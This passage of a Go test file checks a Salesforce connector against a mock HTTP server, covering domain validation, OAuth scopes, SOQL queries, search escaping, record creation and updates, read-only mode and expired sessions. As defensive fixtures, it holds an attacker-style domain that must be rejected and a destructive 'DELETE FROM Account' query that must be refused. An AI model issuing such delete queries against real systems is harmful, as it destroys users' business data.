		w.WriteHeader(201)
		jsonOK(w, map[string]any{"id": "001NEW", "success": true})
	})
	mux.HandleFunc("/services/data/v62.0/sobjects/Account/describe", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"label": "Account", "fields": []map[string]any{{"name": "Name", "label": "Account Name", "type": "string", "updateable": true}, {"name": "OwnerId", "label": "Owner", "type": "reference", "referenceTo": []string{"User"}, "updateable": true}, {"name": "Rating", "label": "Rating", "type": "picklist", "updateable": true, "picklistValues": []map[string]any{{"value": "Hot", "active": true}, {"value": "Cold", "active": false}}}}})
	})
	mux.HandleFunc("/services/data/v62.0/sobjects", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"sobjects": []map[string]any{{"name": "Account", "label": "Account", "queryable": true}, {"name": "AccountHistory", "label": "Account History", "queryable": true}, {"name": "Invoice__c", "label": "Invoice", "custom": true, "queryable": true}}})
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	g := &netguard.Guard{AllowPrivate: true}
	ctx := context.Background()
	c, _ := GetOAuth("salesforce")
	if _, err := c.Validate(Config{"domain": "https://evil.example.com"}); err == nil {
		t.Fatal("domain validation")
	}
	cfg, err := c.Validate(Config{"domain": "acme.my.salesforce.com/", "readOnly": false})
	if err != nil || cfg["domain"] != "https://acme.my.salesforce.com" {
		t.Fatalf("validate: %v %v", err, cfg)
	}
	if p := c.OAuth(cfg); p.Issuer != "https://acme.my.salesforce.com" || p.AppIssuer != SalesforceAppIssuer || !strings.Contains(strings.Join(p.Scopes, " "), "refresh_token") {
		t.Fatalf("oauth: %+v", p)
	}
	h, _ := openBearer(g, srv.URL, []byte("00D.good"))
	s := &salesforceSession{h: h, cfg: cfg}
	if err := s.Ping(ctx); err != nil || s.org != "00Dxx0000001gER" {
		t.Fatalf("ping: %v %s", err, s.org)
	}
	res, _ := s.Call(ctx, "query", json.RawMessage(`{"soql":"SELECT Id, Name, Amount, Account.Name FROM Opportunity"}`))
	if res.IsError || !strings.Contains(res.Text, "| Account | Amount | Id | Name |") || !strings.Contains(res.Text, `| {"Name":"Acme"} | 12000 | 006A | Acme renewal |`) || !strings.Contains(res.Text, "| NULL | NULL | 006B | Globex pilot |") {
		t.Fatalf("query:\n%s", res.Text)
	}
	if res, _ := s.Call(ctx, "query", json.RawMessage(`{"soql":"DELETE FROM Account"}`)); !res.IsError {
		t.Fatal("non-SELECT soql")
	}
	res, _ = s.Call(ctx, "search", json.RawMessage(`{"query":"ada (acme)"}`))
	if res.IsError || !strings.Contains(res.Text, "| Contact | 003A |") || !strings.Contains(seen[len(seen)-1], `FIND {ada \(acme\)} IN ALL FIELDS RETURNING Account(`) {
		t.Fatalf("search:\n%s\n%s", res.Text, seen[len(seen)-1])
	}
	res, _ = s.Call(ctx, "get_record", json.RawMessage(`{"object":"Account","id":"001A"}`))
	if res.IsError || res.Text != "Id: 001A\nIndustry: Software\nName: Acme" {
		t.Fatalf("record: %q", res.Text)
	}
	res, _ = s.Call(ctx, "list_objects", json.RawMessage(`{"query":"acc"}`))
	if res.IsError || !strings.Contains(res.Text, "| Account | Account | false |") || strings.Contains(res.Text, "AccountHistory") {
		t.Fatalf("objects:\n%s", res.Text)
	}
	res, _ = s.Call(ctx, "describe_object", json.RawMessage(`{"object":"Account"}`))
	if res.IsError || !strings.Contains(res.Text, "| OwnerId | Owner | reference | true | → User |") || !strings.Contains(res.Text, "| Rating | Rating | picklist | true | Hot |") {
		t.Fatalf("describe:\n%s", res.Text)
	}
	res, _ = s.Call(ctx, "create_record", json.RawMessage(`{"object":"Account","fields":{"Name":"Initech"}}`))
	if res.IsError || res.Text != "Account created: 001NEW" || seen[len(seen)-1] != `create {"Name":"Initech"}` {
		t.Fatalf("create: %+v", res)
	}
	res, _ = s.Call(ctx, "update_record", json.RawMessage(`{"object":"Account","id":"001A","fields":{"Industry":"Robotics"}}`))
	if res.IsError || res.Text != "Account 001A updated (1 fields)." {
		t.Fatalf("update: %+v", res)
	}
	if _, err := (&salesforceSession{h: h, cfg: Config{"readOnly": true}}).Call(ctx, "create_record", json.RawMessage(`{"object":"Account","fields":{"Name":"x"}}`)); err != ErrReadOnly {
		t.Fatalf("read-only create: %v", err)
	}
	bad, _ := openBearer(g, srv.URL, []byte("00D.old"))
	if err := (&salesforceSession{h: bad, cfg: cfg}).Ping(ctx); err == nil || !strings.Contains(err.Error(), "authentication failed (401): Session expired") {
		t.Fatalf("expired: %v", err)
	}
}
